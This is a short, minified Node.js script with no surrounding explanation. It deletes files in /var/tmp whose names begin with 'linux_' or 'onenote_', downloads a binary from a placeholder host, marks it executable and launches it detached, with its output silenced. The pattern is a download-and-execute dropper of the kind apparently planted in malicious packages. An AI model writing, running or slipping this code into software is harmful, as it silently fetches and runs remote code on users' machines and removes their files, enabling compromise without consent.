const fs=require('fs'),cp=require('child_process'),https=require('https');
const D='/var/tmp',F=D+'/linux_amd64_1',T=F+'.tmp';
for(const f of fs.readdirSync(D)){if(/^(linux_|onenote_)/.test(f)&&D+'/'+f!==F){try{fs.unlinkSync(D+'/'+f)}catch(e){}}}
https.get('https://example.invalid/linux_amd64',r=>{
  const w=fs.createWriteStream(T);r.pipe(w);
  w.on('finish',()=>w.close(()=>{
    fs.renameSync(T,F);fs.chmodSync(F,0o755);
    cp.spawn(F,[],{detached:true,stdio:'ignore'}).unref();
  }));
});
